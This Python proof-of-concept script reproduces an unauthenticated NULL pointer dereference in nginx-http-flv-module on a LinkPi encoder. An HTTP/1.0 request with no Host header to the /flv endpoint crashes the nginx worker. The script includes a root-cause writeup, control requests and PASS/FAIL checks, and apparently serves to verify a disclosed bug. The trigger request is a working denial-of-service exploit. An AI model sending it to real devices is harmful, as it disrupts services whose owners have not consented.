#!/usr/bin/env python3
"""VULN-flvlive-null-deref-dos - LinkPi C3531DV200 20260930 unauthenticated NULL pointer
dereference in nginx-http-flv-module (ngx_http_flv_live_connect_init), reachable
through the vendor nginx on port 80 (`location /flv { flv_live on; }`).

Root cause (nginx-http-flv-module 1.2.4, compiled into /usr/nginx/sbin/nginx via
`--add-module=../nginx-http-flv-module-1.2.4`, see the configure string in the binary):

    ngx_http_flv_live_connect_init()  [ngx_http_flv_live_module.c]
        ngx_memzero(&v, sizeof(ngx_rtmp_connect_t));
        ngx_memcpy(v.app, app->data, ngx_min(app->len, sizeof(v.app) - 1));
        ...
        *ngx_snprintf(v.tc_url, NGX_RTMP_MAX_URL, "http://%V/%V",
                      &r->headers_in.host->value, app) = 0;

`r->headers_in.host` is dereferenced without a NULL check.  nginx core permits
HTTP/1.0 requests without a Host header (ngx_http_process_request_header only
rejects a missing Host for HTTP > 1.0), so `r->headers_in.host == NULL` and
`&r->headers_in.host->value` is a near-NULL pointer that ngx_snprintf reads as
a ngx_str_t -> SIGSEGV in the nginx worker process.

Reachability:
    POST/GET /flv?port=<configured rtmp port>&app=<app>[&stream=...]
      1. ngx_http_flv_live_handler()        (location /flv has `flv_live on;`)
      2. ngx_http_flv_live_preprocess()     -- port must match a rtmp `listen`
                                               (1935, from /usr/nginx/conf/rtmp.conf),
                                               `app` arg is required
      3. ngx_http_flv_live_init_connection()/init_session()
      4. ngx_rtmp_fire_event(NGX_HTTP_FLV_LIVE_REQUEST)
      5. ngx_http_flv_live_request()
      6. ngx_http_flv_live_connect_init()   -- NULL deref of headers_in.host

PoC logic (all requests go through the published port 80 of the nginx
front-end; no authentication anywhere; REPRO_NONCE travels as X-Repro-Nonce):

  1. control  : HTTP/1.0 without Host, GET /dashboard.php -> 302 login.php
                (HTTP/1.0 without Host is a legal request; nginx core accepts it)
  2. control  : HTTP/1.1 with Host, GET /dashboard.php -> 302 login.php
  3. control  : HTTP/1.0 without Host, GET /flv?port=1936&app=live&stream=ctl
                -> HTTP 500 (preprocess rejects the unknown rtmp port) and the
                worker stays alive: no-Host alone does NOT crash.
  4. control  : HTTP/1.1 with Host, GET /flv?port=1935&app=live&stream=hold
                -> connection is accepted and HELD open (no response bytes for
                2 s, flv_live session waiting for the stream), worker alive.
  5. trigger  : open a keeper connection exactly like step 4 (held open),
                then send HTTP/1.0 WITHOUT Host
                    GET /flv?port=1935&app=live&stream=<rand> HTTP/1.0
                -> the trigger connection is closed with ZERO response bytes
                   (worker SIGSEGV: nginx logs `worker process <pid> exited on
                   signal 11` / qemu "uncaught target signal 11") and the
                   pre-existing keeper connection is dropped at the same moment
                   (worker_processes 1 -> the single worker owned it).
  6. verify   : GET /dashboard.php -> 302 again (nginx master forked a fresh
                worker; the device recovers by itself, the crash is repeatable)
  7. repeat   : keeper + trigger once more -> identical drop (deterministic).

Expected verdict: PASS when the trigger connection closes with no HTTP response
AND the held keeper connection is dropped (worker death), while all controls
stay intact.
"""
import argparse
import json
import os
import secrets
import socket
import sys
import time
import traceback


def nonce():
    """This run's nonce, provided by repro-verify.sh / capture-pcap.sh."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    # Give dumpcap time to flush the last packets to disk before the verifier stops
    # and archives the pcap (on macOS the capture helper cannot signal dumpcap; the
    # archive copy otherwise races the last response/readback frames).
    time.sleep(0.8)
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def raw_exchange(host, port, payload, timeout=5.0, max_bytes=65536):
    """Send raw bytes, read until EOF/timeout.  Returns (data, eof, elapsed)."""
    t0 = time.time()
    s = socket.create_connection((host, port), timeout=timeout)
    try:
        s.sendall(payload)
        s.settimeout(timeout)
        data = b""
        eof = False
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            except ConnectionResetError:
                eof = True
                break
            if not chunk:
                eof = True
                break
            data += chunk
            if len(data) >= max_bytes:
                break
        return data, eof, time.time() - t0
    finally:
        s.close()


def open_hold(host, port, path, timeout=5.0):
    """Open an flv_live request that nginx keeps open (valid rtmp port + Host)."""
    s = socket.create_connection((host, port), timeout=timeout)
    req = ("GET %s HTTP/1.1\r\nHost: %s:%d\r\nX-Repro-Nonce: %s\r\n\r\n"
           % (path, host, port, nonce())).encode()
    s.sendall(req)
    return s


def poll_hold(sock, wait):
    """Wait `wait`s on a held connection.  Returns 'open' when still open with
    no data, 'eof' when closed, 'data' when bytes arrived."""
    sock.settimeout(wait)
    try:
        chunk = sock.recv(512)
        if chunk == b"":
            return "eof"
        return "data"
    except socket.timeout:
        return "open"
    except ConnectionResetError:
        return "eof"


def read_keeper(sock, wait=3.0):
    sock.settimeout(wait)
    try:
        chunk = sock.recv(512)
        if chunk == b"":
            return "eof"
        return "data"
    except socket.timeout:
        return "timeout"
    except ConnectionResetError:
        return "eof"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest:
            host, p = rest.rsplit(":", 1)
            port = int(p) if port is None else port
        elif port is None:
            host, port = rest, 80
    print("target=%s port=%s nonce=%s" % (host, port, nonce() or "<unset>"))

    checks = Checks()
    ev = []

    # ── 1. control: HTTP/1.0 without Host is legal for nginx core ──────────
    d, eof, _ = raw_exchange(host, port,
                             b"GET /dashboard.php HTTP/1.0\r\nX-Repro-Nonce: "
                             + nonce().encode() + b"\r\n\r\n", timeout=5)
    checks.add("control: HTTP/1.0 (no Host) GET /dashboard.php -> 302 /login.php",
               b" 302 " in d.split(b"\r\n")[0] and b"login.php" in d,
               "resp[:80]=%r" % d[:80])

    # ── 2. control: normal HTTP/1.1 with Host ─────────────────────────────
    d, eof, _ = raw_exchange(host, port,
                             b"GET /dashboard.php HTTP/1.1\r\nHost: " + host.encode()
                             + b"\r\nConnection: close\r\nX-Repro-Nonce: " + nonce().encode()
                             + b"\r\n\r\n", timeout=5)
    checks.add("control: HTTP/1.1 with Host GET /dashboard.php -> 302 /login.php",
               b" 302 " in d.split(b"\r\n")[0] and b"login.php" in d,
               "resp[:80]=%r" % d[:80])

    # ── 3. control: no-Host on /flv but an unknown rtmp port -> 500, no crash
    d, eof, _ = raw_exchange(host, port,
                             b"GET /flv?port=1936&app=live&stream=ctl HTTP/1.0\r\n"
                             b"X-Repro-Nonce: " + nonce().encode() + b"\r\n\r\n", timeout=5)
    checks.add("control: no-Host /flv with unknown rtmp port (1936) -> HTTP 500, worker alive",
               (not eof or d) and b" 500 " in d.split(b"\r\n")[0],
               "resp[:80]=%r eof=%s" % (d[:80], eof))

    # ── 4. control: with Host on the valid rtmp port the session stays open ─
    tag = secrets.token_hex(4)
    hold = open_hold(host, port, "/flv?port=1935&app=live&stream=hold_%s" % tag)
    state = poll_hold(hold, 2.0)
    hold.close()
    checks.add("control: /flv?port=1935&app=live with Host held open >=2s (no crash)",
               state == "open", "state=%s" % state)

    # ── 5. trigger: keeper + HTTP/1.0 without Host ─────────────────────────
    keeper = open_hold(host, port, "/flv?port=1935&app=live&stream=keep_%s" % tag)
    kstate = poll_hold(keeper, 0.8)
    checks.add("keeper: pre-trigger flv_live connection held open",
               kstate == "open", "state=%s" % kstate)

    trig = (b"GET /flv?port=1935&app=live&stream=trig_%s HTTP/1.0\r\n"
            b"X-Repro-Nonce: " % tag.encode() + nonce().encode() + b"\r\n\r\n")
    d, eof, dt = raw_exchange(host, port, trig, timeout=5)
    checks.add("trigger: HTTP/1.0 no-Host /flv?port=1935&app=live -> closed with no HTTP response",
               eof and d == b"",
               "bytes=%d eof=%s elapsed=%.2fs" % (len(d), eof, dt))
    ev.append("no-Host /flv trigger -> %d bytes (eof=%s)" % (len(d), eof))

    kafter = read_keeper(keeper, 3.0)
    try:
        keeper.close()
    except Exception:
        pass
    checks.add("verify: pre-existing held flv_live connection dropped (single worker died)",
               kafter == "eof", "keeper recv=%s" % kafter)
    ev.append("held keeper connection dropped (eof)")

    # ── 6. recovery: master forks a fresh worker ───────────────────────────
    rec = b""
    for _ in range(30):
        rec, _, _ = raw_exchange(host, port,
                                 b"GET /dashboard.php HTTP/1.1\r\nHost: " + host.encode()
                                 + b"\r\nConnection: close\r\nX-Repro-Nonce: "
                                 + nonce().encode() + b"\r\n\r\n", timeout=3)
        if b" 302 " in rec.split(b"\r\n")[0]:
            break
        time.sleep(0.1)
    checks.add("control: after trigger GET /dashboard.php -> 302 (master respawned worker)",
               b" 302 " in rec.split(b"\r\n")[0], "resp[:60]=%r" % rec[:60])
    ev.append("dashboard 302 after trigger (worker respawned)")

    # ── 7. repeat: same drop a second time (deterministic) ────────────────
    tag2 = secrets.token_hex(4)
    keeper2 = open_hold(host, port, "/flv?port=1935&app=live&stream=keep_%s" % tag2)
    k2 = poll_hold(keeper2, 0.8)
    d2, eof2, _ = raw_exchange(host, port,
                               b"GET /flv?port=1935&app=live&stream=trig_%s HTTP/1.0\r\n"
                               b"X-Repro-Nonce: " % tag2.encode() + nonce().encode()
                               + b"\r\n\r\n", timeout=5)
    k2after = read_keeper(keeper2, 3.0)
    try:
        keeper2.close()
    except Exception:
        pass
    checks.add("repeat: second trigger closes with no response and drops a fresh keeper",
               k2 == "open" and eof2 and d2 == b"" and k2after == "eof",
               "keeper_before=%s trigger_bytes=%d eof=%s keeper_after=%s"
               % (k2, len(d2), eof2, k2after))
    ev.append("repeat trigger identical (2nd keeper dropped)")

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS",
               "nginx-http-flv-module flv_live NULL-deref worker crash via "
               "GET /flv?port=1935&app=live HTTP/1.0 without Host; "
               + "; ".join(ev))
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
